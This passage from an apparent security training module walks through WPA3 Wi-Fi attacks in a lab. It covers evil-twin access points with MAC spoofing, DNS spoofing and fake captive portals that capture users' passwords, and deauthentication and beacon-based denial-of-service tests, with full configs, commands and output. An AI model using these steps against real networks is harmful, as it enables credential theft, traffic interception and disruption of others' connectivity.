From the output above, we can observe that the `HTB-Corp` Wi-Fi network is active with the BSSID `9C:9A:03:39:BD:7A` and has a client connected with the MAC address `62:BD:99:A1:9E:1B`. Next, we'll proceed with the Evil Twin attack to attempt luring the client into connecting to our open-network access point, aiming to capture their clear-text credentials.

---

## Performing the Attack

Since Wi-Fi operates over the wireless medium at the Physical Layer, it depends on MAC addresses from the Data-Link Layer for communication. By deploying a rogue AP with the same MAC address (BSSID) as the legitimate AP, but downgrading the authentication method to `WPA2`, we can deliberately create collision events and disrupt client connections. If the rogue AP's signal strength is stronger than the legitimate AP's, client devices will be unable to connect to the legitimate network, effectively denying service. This forms the foundation of our Evil-Twin Attack strategy.

---


#### General Steps for WPA3 Evil-Twin Attack

1. `Deny Service to the Legitimate AP`: Configure the rogue access point's BSSID to match the target AP's SSID and set the same SSID (network name). Enable the MANA loud option to retransmit beacon frames aggressively, amplifying the effect. Use MANA attack to disrupt client connections to the legitimate access point, forcing them to seek alternative networks.
2. `Deploy an Open-Network AP`: Set up a rogue access point configured as an open network to entice disconnected clients into connecting. This access point should mimic the legitimate AP's SSID and channel for authenticity
3. `Harvest and Validate Credentials`: Once clients connect to the rogue access point, capture their authentication attempts. Extract and validate credentials to determine their validity and potential use.

<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> The captive portal is already pre-configured within the lab environment, allowing direct focus on executing the attack and analyzing the results without needing to set up and configure the entire infrastructure manually.
</div>
<br>


### 1. Deny Service to the Legitimate AP

With IEEE 802.11w, we know that beacon frames remain unprotected. The `MANA` attack takes advantage of that fact, while the `mana_loud` option retransmits beacon frames to steer clients harder towards our rogue AP.

If we configure the rogue AP to match the target but set its authentication to PSK, it will operate in WPA2 mode, making it more disruptive and more likely to attract client connections.

To get started, create a `mac.conf` file with following contents.

```configuration
ssid=HTB-Corp
interface=wlan1
channel=1
hw_mode=g

# Mana Attack Configuration
enable_mana=1
mana_loud=1

# WPA AP Configuration
wpa=2
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
wpa_passphrase=PSKmismatchmaker
```

In this file, we specify many parameters. These parameters can be broken down like the following:

| Item | Description |
| ----------- | ----------- |
| `SSID` | This needs to be the same as the SSID of the target network |
| `Interface` | The interface which we will be hosting the access point on. |
| `Channel` | Configures the access point to operate on selected Wi-Fi channel |
| `hw_mode` | The hw_mode parameter in the hostapd configuration file specifies the hardware mode (frequency band) that the access point should operate in. |
| `enable_mana` | Enables MANA mode, which is the KARMA beacon attack. This will help stations know that our access point exists, making transitions easier and our attack less intrusive. |
| `Mana_loud` | This option sets whether or not all beacons will be retransmitted to clients. If we are attempting to be stealthy, we could set this to zero. |
| `wpa=2` | Enables WPA2 security for the access point. |
| `wpa_key_mgmt` |  Configures WPA2 with Pre-Shared Key (PSK) authentication. |
| `rsn_pairwise` | Specifies CCMP (AES) as the encryption method for WPA2. |
| `wpa_passphrase` | Sets the WPA2 PSK passphrase to "PSKmismatchmaker". |


Next, we use macchanger to modify the MAC address of the wlan1 interface, making it identical to the BSSID of the target AP. 

```shell
sudo ifconfig wlan1 down
```

```shell
sudo macchanger -m 9C:9A:03:39:BD:7A wlan1

Current MAC:   66:e9:37:38:1c:49 (unknown)
Permanent MAC: 66:e9:37:38:1c:49 (unknown)
New MAC:       9c:9a:03:39:bd:7a (unknown)
```

```shell
sudo ifconfig wlan1 up
```

Now, to start the fake access point, we will use [hostapd-mana](https://github.com/sensepost/hostapd-mana). Once it's running, the rogue AP will generate collision events to block clients from accessing the legit network.

```shell
hostapd-mana mac.conf

Configuration file: mac.conf
rfkill: Cannot open RFKILL control device
Using interface wlan1 with hwaddr 9C:9A:03:39:BD:7A and ssid "HTB-Corp"
random: Only 19/20 bytes of strong random data available from /dev/random
random: Not enough entropy pool available for secure operations
WPA: Not enough entropy in random pool for secure operations - update keys later when the first station connects
wlan1: interface state UNINITIALIZED->ENABLED
wlan1: AP-ENABLED 
Unsupported authentication algorithm (3)
handle_auth_cb: STA 62:bd:99:a1:9e:1b not found
MANA - Directed probe request for SSID 'HTB-Corp' from 62:bd:99:a1:9e:1b
MANA - Directed probe request for SSID 'HTB-Corp' from 62:bd:99:a1:9e:1b
```


### 2. Deploy an Open-Network AP

Next, we set up a rogue access point configured as an open network to attract disconnected clients. Our rogue AP will mimic the legitimate AP's SSID and channel to appear authentic. To begin, create an `open.conf` file with the following contents:

```configuration
interface=wlan2
hw_mode=g
ssid=HTB-Corp
channel=1
driver=nl80211
```

This configuration ensures that the rogue AP is broadcasting the same SSID on the same channel as an open network.

Next, we create a config file for the DNS server to manage IP assignments and DNS resolution for clients connected to the rogue AP. For this, we create an `dns.conf` file with the following contents:

```configuration
interface=wlan2
dhcp-range=192.168.0.2,192.168.0.254,255.255.255.0,10h
dhcp-option=3,192.168.0.1
dhcp-option=6,192.168.0.1
server=8.8.4.4
server=8.8.8.8
listen-address=127.0.0.1
address=/#/192.168.0.1
log-dhcp
log-queries
```

In the above config file, the `dhcp-range` defines the range of IPs to be assigned to clients. The `dhcp-option` sets the default gateway (option 3) and DNS server (option 6), `server` points to the DNS servers (Google DNS in this case) and `address` forces all domain queries to redirect to the rogue IP address (192.168.0.1). 

Before starting the DNS server, we stop any running dnsmasq service to avoid conflicts by using the command shown below:

```shell
service dnsmasq stop
```

Then, we launch the DNS server with our custom configuration like so:

```shell
sudo dnsmasq -C dns.conf -d

dnsmasq: started, version 2.90 cachesize 150
dnsmasq: compile time options: IPv6 GNU-getopt DBus no-UBus i18n IDN2 DHCP DHCPv6 no-Lua TFTP conntrack ipset no-nftset auth cryptohash DNSSEC loop-detect inotify dumpfile
dnsmasq-dhcp: DHCP, IP range 192.168.0.2 -- 192.168.0.254, lease time 10h
dnsmasq: using nameserver 8.8.4.4#53
dnsmasq: using nameserver 8.8.8.8#53
dnsmasq: reading /etc/resolv.conf
dnsmasq: using nameserver 8.8.4.4#53
dnsmasq: using nameserver 8.8.8.8#53
dnsmasq: using nameserver 1.1.1.1#53
dnsmasq: read /etc/hosts - 7 names
```

This will initiate the rogue DNS/DHCP server, responsible for assigning IP's to clients who falls victim to our deception.

Next, we need to configure the IP address for wlan2, since that is where our fake access point will be hosted.

```shell
sudo ifconfig wlan2 192.168.0.1/24
ifconfig wlan2
wlan2: flags=4099<UP,BROADCAST,MULTICAST>  mtu 1500
        inet 192.168.0.1  netmask 255.255.255.0  broadcast 192.168.0.255
        ether 02:00:00:00:03:00  txqueuelen 1000  (Ethernet)
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 0  bytes 0 (0.0 B)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

Additionally, we should make sure that IP forwarding is enabled on our attack host. Just in case we have to route victim traffic from the rogue AP to the internet.

```shell
echo 1 > /proc/sys/net/ipv4/ip_forward
```

Similarly, we will execute dnsspoof on the `wlan2` interface. As a result, clients will receive a poisoned response for any DNS query they make, pointing them to the captive portal

```shell
dnsspoof -i wlan2

dnsspoof: listening on wlan2 [udp dst port 53 and not src 192.168.0.1]
```

Finally, we execute hostapd with the `open.conf` file to start the rogue open network. This will broadcast the fake access point, enticing disconnected clients to connect.

```shell
hostapd open.conf

rfkill: Cannot open RFKILL control device
wlan2: interface state UNINITIALIZED->ENABLED
wlan2: AP-ENABLED 
wlan2: STA 62:bd:99:a1:9e:1b IEEE 802.11: authenticated
wlan2: STA 62:bd:99:a1:9e:1b IEEE 802.11: associated (aid 1)
wlan2: AP-STA-CONNECTED 62:bd:99:a1:9e:1b
wlan2: STA 62:bd:99:a1:9e:1b RADIUS: starting accounting session 31FF3C4EF15F915F
```


### 3. Harvest and Validate Credentials

Once the client connects to our rogue open access point, they will be presented with a captive portal designed to mimic the legitimate login page. When they try to authenticate, the captive portal intercepts their login attempt, allowing us to capture the password in clear text for later use.

![NETGEAR Genie page requesting Wi-Fi password to reboot after a router firmware update, with a "Reboot" button.](images/module-304-041.png)

If a user submits their password, the browser sends a POST request to `received.php`, which writes the submitted password to `passes.lst` (our dictionary). We will use this dictionary later to validate captured pre‑shared keys against handshakes with CowPatty. If received.php displays an error during testing, the cause is commonly a file‑permissions issue. it can be resolved with the following command.

```shell
cat /var/www/html/passes.lst 

<SNIP>
```


# SAE Evil Twin Attack

---

Suppose we already know the password of the target WPA3 Wi-Fi network. This knowledge could have been obtained through downgrade attacks, online brute-force attempts, or the use of collider-based evil-twins. With the password in hand, we could then deploy a rogue access point (evil-twin) configured with the same BSSID and ESSID as the legitimate WPA3-SAE network. By doing so, we can potentially execute Man-in-the-Middle (MITM) techniques against clients, intercepting or manipulating network-layer traffic to gain a deeper foothold within the target environment.


In this section, we will focus on how to configure such evil-twins to operate with WPA3-SAE and PMF. We'll set up a Fake Captive Portal to require clients to enter their credentials before they can access the internet.

---

### Perfoming the Attack

To begin, we must first collect information about the target access point. This can be accomplished by enabling monitor mode on our wireless interface using `airmon-ng`, and then scanning for available Wi-Fi networks with `airodump-ng`.

```shell
airmon-ng start wlan0

Found 4 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    182 avahi-daemon
    205 wpa_supplicant
    217 avahi-daemon
    224 NetworkManager

PHY	Interface	Driver		Chipset

phy1	wlan0		htb80211_chipset	HTB ChipSet of 802.11 radio(s) for mac80211
airo
		(mac80211 monitor mode vif enabled for [phy1]wlan0 on [phy1]wlan0mon)
		(mac80211 station mode vif disabled for [phy1]wlan0)
phy3	wlan1		htb80211_chipset	HTB ChipSet of 802.11 radio(s) for mac80211
dphy4	wlan2		htb80211_chipset	HTB ChipSet of 802.11 radio(s) for mac80211
phy5	wlan3		htb80211_chipset	HTB ChipSet of 802.11 radio(s) for mac80211
```


Once our interface is in monitor mode, we can use `airodump-ng` to scan for available Wi-Fi networks and their associated clients. Additionally, we can use the option `-w WPA` to save the output of the scan into a file.

```shell
airodump-ng wlan0mon -w WPA

 CH  1 ][ Elapsed: 24 s ][ 2025-08-23 23:47 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH 
                                         
 D8:D6:3D:EB:29:D5  -28   0       19        0    0   4   54   WPA3 CCMP   SAE  HackMe

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Pro

 D8:D6:3D:EB:29:D5  A6:A6:CB:63:F4:74  -29    0 -11      0        6
```

From the output above, we can determine the following details:

- `BSSID`: D8:D6:3D:EB:29:D5
- `SSID`: HackMe
- `Operating Channel`: 4

Additionally, we already know the password for the Wi-Fi network, which is `basketball`. With this information, we now have sufficient data to configure our `rogue access point`.

The first step is to create and configure the hostapd configuration file (hostapd.conf). This file defines the parameters for our fake AP so that it closely mimics the legitimate one. Below is an example configuration:


```config
ssid=HackMe
interface=wlan1
channel=4
hw_mode=g

wpa=2
wpa_key_mgmt=SAE
rsn_pairwise=CCMP
ieee80211w=2
wpa_passphrase=basketball
```

Key parameters in the above configuration file include:

- `SSID`: Set to match the target AP
- `Channel`: Set to match the target AP
- `Authentication`: WPA3 (wpa_key_mgmt=SAE)
- `ieee80211w`: Management Frame Protection (1=optional, 2=required)
- `WPA Passphrase`: Password of the target AP (i.e: basketball)


Next, we modify the MAC address of the wireless interface that will host the rogue access point (`wlan1`) to match the BSSID of the target access point. 

```shell
sudo ifconfig wlan1 down
sudo macchanger -m D8:D6:3D:EB:29:D5 wlan1
sudo ifconfig wlan1 up
```

Once this configuration file is created, we can launch our rogue AP with:

```shell
sudo hostapd hostapd.conf

wlan1: STA a6:a6:cb:63:f4:74 IEEE 802.11: associated (aid 1)
wlan1: AP-STA-CONNECTED a6:a6:cb:63:f4:74
wlan1: STA a6:a6:cb:63:f4:74 RADIUS: starting accounting session 9C7B42B5FDDE5A1E
wlan1: STA a6:a6:cb:63:f4:74 WPA: pairwise key handshake completed (RSN)
wlan1: EAPOL-4WAY-HS-COMPLETED a6:a6:cb:63:f4:74
```

At this point, any client device that attempts to connect to `HackMe` may unknowingly associate with our rogue AP, enabling us to perform MITM attacks or further manipulations. 

Next, let's use [Nagaw](https://github.com/bransh/Nagaw), an effective tool for creating and managing fake captive portals. By configuring Nagaw with the `-i` option set to the `wlan1` interface and the `-o` option set to the `wlan2` interface, we ensure that clients are initially unable to access the internet and are instead redirected to our captive portal login page. Once clients enter their credentials on the portal, Nagaw will redirect their traffic through the `wlan2` interface, thereby restoring their internet access. In the lab environment, Nagaw is already installed in the `/opt/Nagaw` directory.

```shell
python2 nagaw.py -i wlan1 -o wlan2 -t demo

[*] Starting at 2024-08-28 12:53 ...
[*] Starting dnsmasq ...
[*] Cleaning iptables rules from the system ...
[*] Configuring NAT for providing Internet via wlan2 ...
[*] Configuring iptables for redirecting HTTP(s) to this host ...
[*] Loading phishing scenarios from /opt/Nagaw/template-pages ...
[*] Selecting "Victim Company WiFi Login Page" template ...
[*] Starting HTTP/HTTPS server at ports 80/443 ...
```

Once the Nagaw server is started, it will host a fake captive portal. Clients attempting to access the internet will be redirected to a login page, as shown below.

![Login page for "Secured Wireless Portal" at 10.0.0.1. Fields for Domain\Username and Password, with a "Log In" button. Not secure connection indicated.](images/module-304-042.jpg)


<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> We did not configure DNS, DHCP, or IP forwarding manually, since <b>Nagaw</b> handles these by default.
</div>
<br>


When a client successfully submits their credentials, we can retrieve them from the Nagaw server's output.

```shell
python2 nagaw.py -i wlan1 -o wlan2 -t demo

[*] Starting at 2024-08-28 12:53 ...
[*] Starting dnsmasq ...
[*] Cleaning iptables rules from the system ...
[*] Configuring NAT for providing Internet via wlan2 ...
[*] Configuring iptables for redirecting HTTP(s) to this host ...
[*] Loading phishing scenarios from /opt/Nagaw/template-pages ...
[*] Selecting "Victim Company WiFi Login Page" template ...
[*] Starting HTTP/HTTPS server at ports 80/443 ...
[+] New victim(s):
    MAC: 2e:18:cb:2d:7d:9f / IP: 10.0.0.36
[+] GET request from 10.0.0.36 for http://captive.apple.com/hotspot-detect.html
[+] GET request from 10.0.0.36 for http://captive.apple.com/hotspot-detect.html
[+] GET request from 10.0.0.36 for http://captive.apple.com/fonts/glyphicons-halflings-regular.woff
[+] GET request from 10.0.0.36 for http://captive.apple.com/fonts/glyphicons-halflings-regular.ttf
[+] GET request from 10.0.0.36 for http://captive.apple.com/fonts/glyphicons-halflings-regular.svg
[+] GET request from 10.0.0.36 for http://captive.apple.com/hotspot-detect.html
[D] POST request from 10.0.0.36 for http://captive.apple.com/login
[+] New Credentials obtained from 10.0.0.36 :
    -> {u'username': u'Beast', u'password': u'Admin@123'}
[*] Providing internet access to 10.0.0.36 ...
```

<div class="alert alert-primary fade show" role="alert">
  <i class="mdi mdi-information-outline mr-2"></i> <b>Note:</b> For demonstration purposes in the lab, we used Nagaw's default captive portal template by specifying `-t demo`. However, in real-world scenarios, it is advisable to customize the captive portal to make it appear more familiar and authentic to the target.
</div>
<br>

---

## Next Steps

In this section, we used `Nagaw` to create a fake captive portal. However, we could also perform `SSL interception` using `Ettercap`, or launch a `DNS spoofing` attack by leveraging `Wifipumpkin3` to host the rogue access point, as demonstrated in the [Wi-Fi Evil Twin Attacks](https://academy.hackthebox.com/module/details/291)  module. In the next section, we will examine how to test WPA3 configurations and implementations against DoS and Dragondrain attacks using the WiFi-Framework.


# SAE DOS Attacks

---

To test WPA3 configurations and implementations against `DOS` and `Dragondrain` attacks, we can use the [WiFi-Framework](https://github.com/domienschepers/wifi-framework) developed by [Domienschepers](https://github.com/domienschepers) and [Mathy Vanhoef](https://wpa3.mathyvanhoef.com/). This framework enables us to [test](https://github.com/domienschepers/wifi-framework/blob/master/docs/WPA3.md) WPA3 networks against DOS attacks once we have obtained the `password` for the target Wi-Fi network.

---

### Install WiFi-Framework

In the lab environment, the WiFi-Framework has already been installed under the `/opt` directory. To install WiFi-Framework, below steps can be followed:

```bash
# Update package lists and install dependencies
apt update -y
apt-get install git make gcc python3-venv python3-pip net-tools libdbus-1-dev libnl-3-dev libnl-genl-3-dev libnl-route-3-dev libgcrypt-dev libssl-dev -y

# Clone the WiFi-Framework repository
git clone https://github.com/domienschepers/wifi-framework.git
cd wifi-framework/dependencies

# Build required dependencies
./build.sh

# Setup Python environment and scripts
cd ../setup
./pysetup.sh

# Initialize and update git submodules
git submodule init
git submodule update

# Clone and set up libwifi
git clone https://github.com/vanhoefm/libwifi
cd libwifi

# Install Python packages
pip3 install pbkdf2
pip3 install -r requirements.txt
```


Using WiFi-Framework we can test our target network's WPA3 configuration for the following vulnerabilities as shown in wifi-framwork [test-cases](https://github.com/domienschepers/wifi-framework/blob/master/docs/WPA3.md):

1. PMF Deauthentication (CVE-2019-16275)
2. Beacon Channel Switch Announcement Denial-of-Service
3. Beacon Bandwidth Denial-of-Service
4. Crashing APs through SAE-Flooding

---

### 1. PMF Deauthentication (CVE-2019-16275)

Some WPA3 access points are vulnerable to [CVE-2019-16275](https://nvd.nist.gov/vuln/detail/CVE-2019-16275), which allows an attacker to [disconnect](https://w1.fi/security/2019-7/ap-mode-pmf-disconnection-protection-bypass.txt) all clients from a network that enforces IEEE 802.11w (Protected Management Frames). For example, the WiFi-Framework includes code that demonstrates exploitation of this vulnerability:

#### Using WiFi-Framework

To begin, the example script of WiFi-Framework relies on the supplicant configuration file located at `./setup/supplicant.conf` within the cloned `WiFi-Framework` folder inside `/opt` directory. This file can be edited to include the retrieved password from prior exploitation, as well as the target ESSID. The supplicant configuration is responsible for establishing a connection to the target network.

```config
ctrl_interface=/var/run/wpa_supplicant

network={
    ssid="HTB-WPAtomic"
    proto=RSN
    key_mgmt=SAE
    sae_password="basketball"
    ieee80211w=2
}
```

- `ssid` – the name of the target Wi-Fi network.
- `proto` – security protocol used (RSN for WPA2/WPA3).
- `key_mgmt` – key management protocol (SAE for WPA3-SAE).
- `sae_password` – the retrieved password of the target Wi-Fi network.
- `ieee80211w` – management frame protection (2 = required).
- `ctrl_interface` – path for communication with the wpa_supplicant daemon.


We will use Airodump-ng to monitor our target access point. This allows us to observe the behavior of clients connected to the network in real time.

```shell
sudo airodump-ng -c 1 --bssid 02:00:00:00:00:00 wlan0mon

 CH  1 ][ Elapsed: 54 s ][ xxxx-xx-xx xx:xx

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 02:00:00:00:00:00  -56   0        7        0    0   1  324   WPA3 CCMP   SAE  HTB-WPAtomic    

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 02:00:00:00:00:00  0e:fc:d0:82:d6:95  -45    0 -24      0        9 
```

In a second terminal, we can initiate our attack test. This is done using the `run.py` script, where we specify the name of our interface and the example test we wish to execute.

```shell
source setup/venv/bin/activate
./run.py wlan1 example-pmf-deauth

[xx:xx:xx] Using interface monwlan1 (rt2800usb) to inject frames.
[xx:xx:xx] Starting daemon using: ./dependencies/hostap_2_10/wpa_supplicant/wpa_supplicant -Dnl80211 -i wlan1 -c ./setup/supplicant.conf -W -K
Successfully initialized wpa_supplicant
wlan1: SME: Trying to authenticate with 02:00:00:00:00:00 (SSID='HTB-WPAtomic' freq=2422 MHz)
wlan1: SME: Trying to authenticate with 02:00:00:00:00:00 (SSID='HTB-WPAtomic' freq=2422 MHz)
wlan1: PMKSA-CACHE-ADDED 02:00:00:00:00:00 0
wlan1: Trying to associate with 02:00:00:00:00:00 (SSID='HTB-WPAtomic' freq=2422 MHz)
wlan1: Associated with 02:00:00:00:00:00
wlan1: CTRL-EVENT-SUBNET-STATUS-UPDATE status=0
wlan1: CTRL-EVENT-REGDOM-CHANGE init=COUNTRY_IE type=COUNTRY alpha2=US
wlan1: WPA: Key negotiation completed with 02:00:00:00:00:00 [PTK=CCMP GTK=CCMP]
wlan1: CTRL-EVENT-CONNECTED - Connection to 02:00:00:00:00:00 completed [id=0 id_str=]
wlan1: TRANSITION-DISABLE 01
[xx:xx:xx] Loaded pairwise and group encryption keys.
[xx:xx:xx] Trigger = Connected.
[xx:xx:xx] Generating example-pmf-deauth test case.
[xx:xx:xx] Injected <Dot11  subtype=Association Request type=Management addr1=02:00:00:00:00:00 (RA=DA) addr2=ff:ff:ff:ff:ff:ff (TA=SA) addr3=02:00:00:00:00:00 (BSSID/STA) |<Dot11AssoReq  |>>
```

The PMF Deauthentication example operates as follows:

1. The supplicant file is used to authenticate and establish a connection with the target access point.
2. Once the connection is established and the WPA key negotiation is complete, the framework begins executing the deauthentication test case.
3. If the access point is vulnerable, a protected deauthentication frame is transmitted to all connected stations using the broadcast address ff:ff:ff:ff:ff:ff.

This sequence allows the framework to test whether the AP properly enforces Management Frame Protection (PMF) against deauthentication attacks.


To verify if our access point is vulnerable, we can refer back to the Airodump-ng session in the first terminal. If we observe a captured PMKID or WPA handshake, it indicates that the target AP is likely vulnerable to CVE-2019-16275.

```shell
CH  1 ][ Elapsed: 1 min ][ xxxx-xx-xx xx:xx ][ PMKID found: 02:00:00:00:00:00

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 02:00:00:00:00:00  -52   0       25        0    0   1   54   WPA2 CCMP   PSK  HTB-WPAtomic    

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 02:00:00:00:00:00  0e:fc:d0:82:d6:95  -29    0 - 1      0        7
```

It is recommended to perform this test multiple times, as clients may periodically reconnect to the AP, which can affect the consistency of handshake captures.


#### Using WPA3-Attacks-IDS

We can also leverage the Deauth script from the [WPA3-Attacks-IDS](https://github.com/neildalal/WPA3-Attacks-IDS) repository to perform a PMF Deauthentication attack. Unlike the `supplicant-based` method, which connects to the target AP and transmits deauthentication frames, this approach involves hosting a `rogue AP` with the same BSSID and ESSID as the target. As a result, new clients attempting to join the legitimate network will be denied access. This method is generally more effective and has a higher success rate.

We begin by creating a configuration file for hostapd called `hostapd.conf`:

```config
ctrl_interface=/var/run/hostapd
interface=wlan1
bssid=02:00:00:00:00:00
ssid=HTB-WPAtomic
channel=1
hw_mode=g
ieee80211w=2
wpa=2
wpa_key_mgmt=SAE
rsn_pairwise=CCMP
wpa_passphrase=basketball
```

Once the configuration file is prepared, we need to manually compile hostapd 2.9. Before compiling, replace the `ieee802_11.c` file inside the `src/ap` directory with the modified version from the [WPA3-Attacks-IDS repository](https://raw.githubusercontent.com/neildalal/WPA3-Attacks-IDS/refs/heads/main/Attacks/Deauthentication/ieee802_11.c).

```shell
rm -rf /opt/hostapd-2.9/src/ap/ieee802_11.c
cp /opt/ieee802_11.c /opt/hostapd-2.9/src/ap/ieee802_11.c
```

Next, build hostapd with the required options:

```shell
cd /opt/hostapd-2.9/hostapd
cp defconfig .config
echo "CONFIG_IEEE80211W=y"   >> .config
echo "CONFIG_EAP=y"          >> .config
echo "CONFIG_EAP_TLS=y"      >> .config
echo "CONFIG_EAP_PEAP=y"     >> .config
echo "CONFIG_EAP_TTLS=y"     >> .config
echo "CONFIG_EAP_MSCHAPV2=y" >> .config
echo "CONFIG_TLS=openssl"    >> .config
echo "CONFIG_SAE=y"          >> .config
echo "CONFIG_LIBNL32=y"      >> .config
make
```

Finally, we can launch the rogue access point with the following command:

```shell
/opt/hostapd-2.9/hostapd/hostapd hostapd.conf 

Configuration file: hostapd.conf
Using interface wlan1 with hwaddr 02:00:00:00:00:00 and ssid "HTB-WPAtomic"
random: Only 18/20 bytes of strong random data available
random: Not enough entropy pool available for secure operations
WPA: Not enough entropy in random pool for secure operations - update keys later when the first station connects
wlan1: interface state UNINITIALIZED->ENABLED
wlan1: AP-ENABLED 
wlan1: STA 0e:fc:d0:82:d6:95 IEEE 802.11: Station tried to associate before authentication (aid=0 flags=0x0)
wlan1: STA 0e:fc:d0:82:d6:95 IEEE 802.11: authenticated
wlan1: STA 0e:fc:d0:82:d6:95 IEEE 802.11: Station tried to associate before authentication (aid=0 flags=0x0)
wlan1: STA 0e:fc:d0:82:d6:95 IEEE 802.11: authenticated
wlan1: STA 0e:fc:d0:82:d6:95 IEEE 802.11: Station tried to associate before authentication (aid=0 flags=0x0)
```

Since we explicitly defined the BSSID of the target AP inside the `hostapd.conf` file, the interface hosting the rogue AP will automatically assume this MAC address. Therefore, we do not need to manually change the MAC using `macchanger`.

Once the rogue AP is running, we can monitor the target channel using `airodump-ng`. Initially, we will observe a `PMKID capture` as the client connects to our rogue AP:

```shell
 CH  1 ][ Elapsed: 2 mins ][ 2025-09-04 09:12 ][ PMKID found: 02:00:00:00:00:00 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 02:00:00:00:00:00  -47 100     3274       12    0   1  270   WPA3 CCMP   SAE  HTB-WPAtomic                                  

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes
                                               
 02:00:00:00:00:00  0e:fc:d0:82:d6:95  -29    1e- 1      0       56  PMKID  HTB-WPAtomic 
```

After waiting a short while, we can see that the client is no longer associated with the AP, confirming that the deauthentication attack is working as intended:

```shell
 CH  1 ][ Elapsed: 11 mins ][ xxxx-xx-xx xx:xx

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 02:00:00:00:00:00  -47 100    13114        0    0   1  270   WPA3 CCMP   SAE  HTB-WPAtomic                                  

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes
                                                   
 (not associated)   0e:fc:d0:82:d6:95  -29    0 - 1      0       14 
```

This behavior validates the effectiveness of the `rogue AP` + `PMF deauthentication attack`, as legitimate clients are forcibly disconnected and prevented from re-joining.


---

### 2. Beacon Channel Switch Announcement Denial-of-Service

Under the IEEE 802.11w standard, beacon frames are still considered unprotected management frames. This raises an interesting scenario:

`What if a beacon is sent to clients with a Channel Switch Announcement (CSA)?`

In many cases, when clients receive a CSA, they will disconnect from the access point and attempt to reconnect on a different channel. This behavior can potentially be abused as part of a disruption technique. We can leverage the WiFi-Framework to conduct such an attack and observe its impact on connected clients.

When launching this test out of the box, you may encounter a conflict because it shares the same class name with the Beacon-Bandwidth test (`class DosBeaconCSA(Test)`). 

To resolve this, open `test-dos.py` in your preferred text editor and update line 7 to:

```python
class DosBeaconCSA2(Test)
```

This ensures the class names are unique and prevents execution errors.

We want to monitor the target AP as in the previous test. If clients automatically reconnect to the network after a short period, it indicates that the vulnerability exists.

```shell
sudo airodump-ng -c 1 --bssid 02:00:00:00:00:00 wlan0mon

 CH  1 ][ Elapsed: 18 s ][ xxxx-xx-xx xx:xx 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 02:00:00:00:00:00    0 100      197      135   15   1  324   WPA3 CCMP   SAE  HTB-WPAtomic    

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes

 02:00:00:00:00:00  0e:fc:d0:82:d6:95  -24    6e-24      0      211                      
```


This test relies on an AP broadcasting a channel switch announcement (CSA) to nearby clients. To configure it, edit the hostapd configuration file in the setup directory:

```config
ctrl_interface=/var/run/hostapd
driver=nl80211

ssid=HTB-WPAtomic
channel=1

hw_mode=g
ieee80211n=1
ieee80211w=2

auth_algs=1
wpa=2
wpa_key_mgmt=SAE
rsn_pairwise=CCMP
wpa_passphrase=basketball
```

Within this configuration, we define the ESSID and channel of the target AP. If re-running the test, you may also set the passphrase to the recovered PSK for authenticity.

Launch the attack in a separate terminal using:

```shell
sudo python3 run.py wlan0 dos-beacon-csa

[xx:xx:xx] Using interface monwlan0 (rt2800usb) to inject frames.
[xx:xx:xx] Starting daemon using: ./dependencies/hostap_2_10/hostapd/hostapd -i wlan0 ./setup/hostapd.conf -K
wlan0: interface state UNINITIALIZED->ENABLED
wlan0: AP-ENABLED 
[xx:xx:xx] Trigger = NoTrigger.
[xx:xx:xx] Generating dos-beacon-csa test case.
wlan0: STA 0e:fc:d0:82:d6:95 IEEE 802.11: authenticated
wlan0: STA 0e:fc:d0:82:d6:95 IEEE 802.11: authenticated
wlan0: STA 0e:fc:d0:82:d6:95 IEEE 802.11: authenticated
```


Finally, return to the Airodump-ng session to determine if clients are vulnerable. A successful test is indicated by:

1. `Clients disconnecting and reconnecting`.
2. `Evidence of a WPA handshake or, in some cases, a PMKID being captured`.

We can potentially re-execute this attack by spoofing our MAC address and providing the password if our objective is to deny service. In a penetration testing engagement, this may be done for several reasons:

1. `Credential Harvesting` – To force clients onto a rogue captive portal in order to capture login credentials.
2. `Replication of Results` – To re-test and validate findings during multiple stages of the assessment.
3. `Verification of Vulnerability` – To further confirm the applicability and reliability of the discovered weakness.

---

### 3. Beacon Bandwidth DoS

Beacon Bandwidth Denial-of-Service exists due to the way certain clients handle bandwidth configuration. In this test, the WiFi-Framework modifies the beacon frames by swapping the primary and secondary channel settings. Some clients interpret this incorrectly and subsequently disconnect, resulting in a denial-of-service condition.

As with the previous tests, we first need to ensure that the hostapd.conf file within the setup directory is configured to match the parameters of our target access point. This includes specifying the correct ESSID and operating channel. Additionally, we should add the retrieved or recovered PSK of the target AP so that the WiFi-Framework can properly authenticate during the test.

```config
ctrl_interface=/var/run/hostapd
driver=nl80211

ssid=HTB-WPAtomic
channel=1

hw_mode=g
ieee80211n=1
ieee80211w=2

auth_algs=1
wpa=2
wpa_key_mgmt=SAE
rsn_pairwise=CCMP
wpa_passphrase=basketball
```

Next, we may choose to spoof our MAC address to match the BSSID of the target access point. This helps the crafted beacon frames appear to have originated from the legitimate AP:

```shell
sudo ifconfig wlan0 down  
sudo macchanger -m 02:00:00:00:00:00 wlan0  
sudo ifconfig wlan0 up  
```

Finally, to initiate our test, we once again run `run.py`, providing the name of our interface and the test case we want to execute:

```shell
sudo python3 run.py wlan0 "dos-beacon-bandwidth"
```

